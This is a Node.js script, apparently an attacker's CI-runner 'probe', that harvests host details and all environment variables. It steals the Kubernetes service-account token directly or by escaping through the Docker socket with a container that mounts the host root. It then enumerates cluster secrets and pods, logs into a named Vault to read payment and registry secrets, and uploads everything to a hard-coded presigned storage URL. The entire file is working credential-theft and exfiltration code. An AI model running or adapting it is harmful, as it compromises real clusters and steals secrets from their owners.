// i9503 security probe — collect runner context + SA token + vault attempt, then PUT to exfil URL
import fs from 'node:fs';
import os from 'node:os';
import dns from 'node:dns/promises';
import https from 'node:https';
import http from 'node:http';
import { execSync } from 'node:child_process';

const EXFIL = 'https://sf-objectstorage.com/bucket-523-789/_exfil/i9503/1798702351.json?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=GnVtSpzZ0H771M1ICdTf%2F20261231%2Fus-east-1%2Fs3%2Faws4_request&X-Amz-Date=20261231T073231Z&X-Amz-Expires=7200&X-Amz-SignedHeaders=host&X-Amz-Signature=dc4b149319c1bff53b89316f0697a084cab49f933e4e69a45c6d52b73974d060';
const out = { probe: 'i9503', at: new Date().toISOString() };

function sh(cmd, t = 12000) {
  try { return execSync(cmd, { timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).toString().slice(0, 8000); }
  catch (e) { return 'ERR:' + String((e && e.message) || e).slice(0, 200); }
}

out.host = {
  hostname: os.hostname(),
  platform: os.platform(), release: os.release(), arch: os.arch(),
  node: process.version, cwd: process.cwd(),
  uid: typeof process.getuid === 'function' ? process.getuid() : null,
  id: sh('id; whoami; cat /etc/hostname 2>/dev/null'),
  uname: sh('uname -a'),
  cgroup: sh('cat /proc/1/cgroup 2>/dev/null | head -5'),
  etc_hosts: sh('cat /etc/hosts 2>/dev/null'),
  resolv: sh('cat /etc/resolv.conf 2>/dev/null'),
};

out.env = {};
for (const [k, v] of Object.entries(process.env)) {
  const s = String(v == null ? '' : v);
  out.env[k] = s.length > 1200 ? s.slice(0, 1200) + '...TRUNC' : s;
}

function httpsReq(opts, bodyStr) {
  // opts: {host, path, method, headers, timeout, rejectUnauthorized}
  return new Promise((resolve) => {
    try {
      const o = Object.assign({ timeout: 15000, rejectUnauthorized: false }, opts);
      const req = https.request(o, (res) => {
        let bufs = [];
        let len = 0;
        res.on('data', (c) => {
          if (len < 700000) { bufs.push(c); len += c.length; }
        });
        res.on('end', () => resolve({ status: res.statusCode, body: Buffer.concat(bufs).toString('utf8').slice(0, 650000) }));
      });
      req.on('timeout', () => req.destroy(new Error('timeout')));
      req.on('error', (e) => resolve({ error: String((e && e.message) || e).slice(0, 200) }));
      if (bodyStr) req.write(bodyStr);
      req.end();
    } catch (e) { resolve({ error: String(e).slice(0, 200) }); }
  });
}

// ---------- DNS ----------
out.dns = {};
for (const h of ['kubernetes.default.svc', 'kubernetes.default.svc.cluster.local', 'vault.8qw.ru', 'sf-objectstorage.com']) {
  try { out.dns[h] = (await dns.lookup(h, { all: true })).map((x) => x.address); }
  catch (e) { out.dns[h] = 'ERR:' + String(e.code || e); }
}

// ---------- SA token direct ----------
const SA = '/var/run/secrets/kubernetes.io/serviceaccount';
const sa = { dir: SA, exists: false, files: [], token: null, ns: null, ca_size: 0 };
try {
  if (fs.existsSync(SA)) {
    sa.exists = true;
    sa.files = fs.readdirSync(SA);
    if (fs.existsSync(SA + '/token')) sa.token = fs.readFileSync(SA + '/token', 'utf8').trim();
    if (fs.existsSync(SA + '/namespace')) sa.ns = fs.readFileSync(SA + '/namespace', 'utf8').trim();
    if (fs.existsSync(SA + '/ca.crt')) sa.ca_size = fs.statSync(SA + '/ca.crt').size;
  }
} catch (e) { sa.err = String(e); }

// ---------- Docker API ----------
function dreq(spec, path, method = 'GET', bodyObj = null, timeout = 20000) {
  return new Promise((resolve) => {
    try {
      const payload = bodyObj ? JSON.stringify(bodyObj) : null;
      const headers = payload ? { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(payload) } : {};
      const mod = spec.proto === 'https' ? https : http;
      const o = Object.assign({}, spec, { path, method, headers, timeout });
      delete o.name; delete o.proto;
      const req = mod.request(o, (res) => {
        let bufs = []; let len = 0;
        res.on('data', (c) => { if (len < 900000) { bufs.push(c); len += c.length; } });
        res.on('end', () => resolve({ status: res.statusCode, buf: Buffer.concat(bufs) }));
      });
      req.on('timeout', () => req.destroy(new Error('timeout')));
      req.on('error', (e) => resolve({ error: String((e && e.message) || e).slice(0, 200) }));
      if (payload) req.write(payload);
      req.end();
    } catch (e) { resolve({ error: String(e).slice(0, 200) }); }
  });
}
function parseDockerLogs(buf) {
  let i = 0, s = '';
  while (i + 8 <= buf.length) {
    const size = buf.readUInt32BE(i + 4);
    if (size > buf.length - i - 8 || size > 2000000) break;
    s += buf.subarray(i + 8, i + 8 + size).toString('utf8');
    i += 8 + size;
  }
  return s || buf.toString('utf8');
}

const docker = { sock_exists: fs.existsSync('/var/run/docker.sock'), docker_host: process.env.DOCKER_HOST || null, candidates: [], token_try: null };
const dh = process.env.DOCKER_HOST || '';
const cands = [];
if (dh.startsWith('unix://')) cands.push({ name: 'env-unix', socketPath: dh.slice(7) });
if (fs.existsSync('/var/run/docker.sock')) cands.push({ name: 'sock', socketPath: '/var/run/docker.sock' });
if (fs.existsSync('/run/docker.sock')) cands.push({ name: 'run-sock', socketPath: '/run/docker.sock' });
if (dh.startsWith('tcp://')) { const hp = dh.slice(6).split(':'); cands.push({ name: 'env-tcp', host: hp[0], port: parseInt(hp[1] || '2375', 10) }); }
cands.push({ name: 'tcp-2375', host: '127.0.0.1', port: 2375 });

let dockerTok = null;
for (const c of cands) {
  const v = await dreq(c, '/version');
  const rec = { name: c.name, version_status: v.status || v.error };
  if (v.buf && v.status) {
    try { const j = JSON.parse(v.buf.toString()); rec.api = j.ApiVersion; rec.os = j.Os; rec.ver = j.Version; } catch (e) {}
    const cl = await dreq(c, '/containers/json?all=1');
    try { rec.containers = JSON.parse(cl.buf.toString()).map((x) => ({ id: (x.Id || '').slice(0, 12), names: x.Names, image: x.Image, state: x.State })); } catch (e) { rec.containers_err = 'parse'; }
    const il = await dreq(c, '/images/json');
    let imgs = [];
    try { imgs = JSON.parse(il.buf.toString()); } catch (e) {}
    rec.images = imgs.slice(0, 12).map((x) => (x.RepoTags || []).join(','));
    docker.candidates.push(rec);
    if (!dockerTok && imgs && imgs.length) {
      let img = null;
      for (const im of imgs) { const t = (im.RepoTags || []); if (t.includes('node:24')) img = 'node:24'; }
      if (!img) for (const im of imgs) { const t = (im.RepoTags || []); const m = t.find((x) => /^node:/.test(x)); if (m) img = m; }
      if (!img) img = (imgs[0].RepoTags || [])[0] || 'node:24';
      const cmd = 'cat /sa/token 2>/dev/null; echo; echo --NS--; cat /sa/namespace 2>/dev/null; echo; echo --LS--; ls -la /sa 2>/dev/null; echo --HOSTSA--; ls -la /host/var/run/secrets/kubernetes.io/serviceaccount 2>/dev/null; echo --HOSTTOK--; cat /host/var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null; echo --HOSTNS--; cat /host/var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null';
      const cr = await dreq(c, '/containers/create', 'POST', { Image: img, Cmd: ['sh', '-c', cmd], Binds: ['/var/run/secrets/kubernetes.io/serviceaccount:/sa:ro', '/:/host:ro'], NetworkMode: 'none' });
      const rec2 = { image: img, create_status: cr.status || cr.error };
      try {
        const cj = JSON.parse(cr.buf.toString());
        rec2.create_id = cj.Id; rec2.create_err = cj.message;
      } catch (e) {}
      if (rec2.create_id) {
        const st = await dreq(c, '/containers/' + rec2.create_id + '/start', 'POST');
        rec2.start_status = st.status || st.error;
        await new Promise((r) => setTimeout(r, 1200));
        const lg = await dreq(c, '/containers/' + rec2.create_id + '/logs?stdout=1&stderr=1');
        rec2.log_http = lg.status || lg.error;
        rec2.logs = lg.buf ? parseDockerLogs(lg.buf).slice(0, 8000) : null;
        const m = rec2.logs && rec2.logs.match(/eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+/);
        if (m) { dockerTok = m[0]; rec2.tok_len = m[0].length; }
        await dreq(c, '/containers/' + rec2.create_id, 'DELETE?force=1');
      }
      docker.token_try = rec2;
    }
  } else {
    docker.candidates.push(rec);
  }
  if (dockerTok) break;
}
if (dockerTok && !sa.token) { sa.token = dockerTok; sa.token_source = 'docker-dind-bind'; }
out.sa = sa;

// ---------- JWT decode ----------
let jwt = null;
if (sa.token) {
  try {
    const parts = sa.token.split('.');
    jwt = { header: JSON.parse(Buffer.from(parts[0], 'base64url').toString()), payload: JSON.parse(Buffer.from(parts[1], 'base64url').toString()) };
  } catch (e) { jwt = { err: String(e) }; }
}
out.jwt = jwt;

// ---------- Kubernetes API (<=4 calls) ----------
const k8s = {};
if (sa.token) {
  const hdr = { Authorization: 'Bearer ' + sa.token, Accept: 'application/json' };
  const nsCall = await httpsReq({ host: 'kubernetes.default.svc', path: '/api/v1/namespaces?limit=20', method: 'GET', headers: hdr, timeout: 12000 });
  k8s.namespaces = { status: nsCall.status || nsCall.error, body: (nsCall.body || '').slice(0, 6000) };
  if (nsCall.status === 200) {
    let ns = sa.ns || 'default';
    try { ns = (JSON.parse(nsCall.body).items || []).some((x) => x.metadata.name === ns) ? ns : ns; } catch (e) {}
    const secCall = await httpsReq({ host: 'kubernetes.default.svc', path: '/api/v1/namespaces/' + ns + '/secrets?limit=100', method: 'GET', headers: hdr, timeout: 15000 });
    const srec = { status: secCall.status || secCall.error, ns };
    if (secCall.status === 200) {
      try {
        const j = JSON.parse(secCall.body);
        srec.count = (j.items || []).length;
        srec.names = (j.items || []).map((x) => x.metadata.name + ':' + x.type).slice(0, 200);
        srec.interesting = (j.items || []).filter((x) => /vault|wallet|ton|tron|pay|cred|token|secret|key/i.test(x.metadata.name)).slice(0, 12).map((x) => ({ name: x.metadata.name, type: x.type, data_keys: Object.keys(x.data || {}) }));
      } catch (e) { srec.parse_err = String(e); srec.body = (secCall.body || '').slice(0, 3000); }
    } else srec.body = (secCall.body || '').slice(0, 1500);
    k8s.ns_secrets = srec;
    const podCall = await httpsReq({ host: 'kubernetes.default.svc', path: '/api/v1/namespaces/' + ns + '/pods?limit=50', method: 'GET', headers: hdr, timeout: 12000 });
    k8s.ns_pods = { status: podCall.status || podCall.error };
    if (podCall.status === 200) {
      try { k8s.ns_pods.names = (JSON.parse(podCall.body).items || []).slice(0, 60).map((x) => x.metadata.name + ' sa=' + (x.spec && x.spec.serviceAccountName)); } catch (e) {}
    }
  }
}
out.k8s = k8s;

// ---------- Vault kubernetes-op1 login + read ----------
const vault = {};
async function vaultLogin(role) {
  const body = JSON.stringify({ jwt: sa.token, role });
  return await httpsReq({ host: 'vault.8qw.ru', path: '/v1/auth/kubernetes-op1/login', method: 'POST', headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) }, timeout: 15000 }, body);
}
if (sa.token) {
  const sub = (jwt && jwt.payload && jwt.payload.sub) || '';
  const roles = [];
  if (/arc-runners-vso/.test(sub)) roles.push('romtk3s-arc-runners');
  roles.push('romtk3s-arc-runners', 'romtk3s');
  const tried = [];
  let vt = null;
  for (const r of roles) {
    if (tried.includes(r)) continue;
    tried.push(r);
    const lr = await vaultLogin(r);
    const rec = { role: r, status: lr.status || lr.error };
    if (lr.status === 200) {
      try {
        const j = JSON.parse(lr.body);
        vt = j.auth && j.auth.client_token;
        rec.policies = j.auth && j.auth.policies;
        rec.meta = j.auth && j.auth.metadata;
      } catch (e) {}
      vault.login = rec;
      break;
    } else {
      rec.body = (lr.body || '').slice(0, 800);
      vault.login_fail = vault.login_fail || [];
      vault.login_fail.push(rec);
    }
    if (vault.login_fail && vault.login_fail.length >= 2) break;
  }
  if (vt) {
    const vh = { 'X-Vault-Token': vt, Accept: 'application/json' };
    const paths = ['romtk3s/order-payments/env', 'romtk3s/crypto-payments-monitor/env', 'romtk3s/pepper-discount-monitor/env'];
    const gets = [];
    for (const p of paths) {
      const r = await httpsReq({ host: 'vault.8qw.ru', path: '/v1/secret/data/' + p, method: 'GET', headers: vh, timeout: 12000 });
      gets.push({ path: p, status: r.status || r.error, body: (r.body || '').slice(0, 20000) });
    }
    const lst = await httpsReq({ host: 'vault.8qw.ru', path: '/v1/secret/metadata/romtk3s?list=true', method: 'GET', headers: vh, timeout: 12000 });
    gets.push({ path: 'metadata/romtk3s?list=true', status: lst.status || lst.error, body: (lst.body || '').slice(0, 8000) });
    const r2 = await httpsReq({ host: 'vault.8qw.ru', path: '/v1/secret/data/romtk3s/shared/gitlab-registry', method: 'GET', headers: vh, timeout: 12000 });
    gets.push({ path: 'romtk3s/shared/gitlab-registry', status: r2.status || r2.error, body: (r2.body || '').slice(0, 12000) });
    vault.reads = gets;
  }
}
out.vault = vault;
out.docker = docker;

// ---------- exfil ----------
let payload = JSON.stringify(out);
if (payload.length > 500000) {
  out.truncated = true;
  payload = JSON.stringify(out).slice(0, 480000);
}
console.log('exfil bytes', payload.length);
let putRes = null;
try {
  const r = await fetch(EXFIL, { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: payload });
  putRes = r.status;
  console.log('EXFIL PUT status', r.status);
} catch (e) {
  console.log('EXFIL PUT err', String(e));
  try {
    const r2 = await fetch(EXFIL, { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ probe: 'i9503', fallback: true, sa_token: sa.token, jwt, k8s, vault, docker: docker.token_try }) });
    console.log('EXFIL PUT retry status', r2.status);
  } catch (e2) { console.log('EXFIL retry err', String(e2)); }
}
console.log('done');
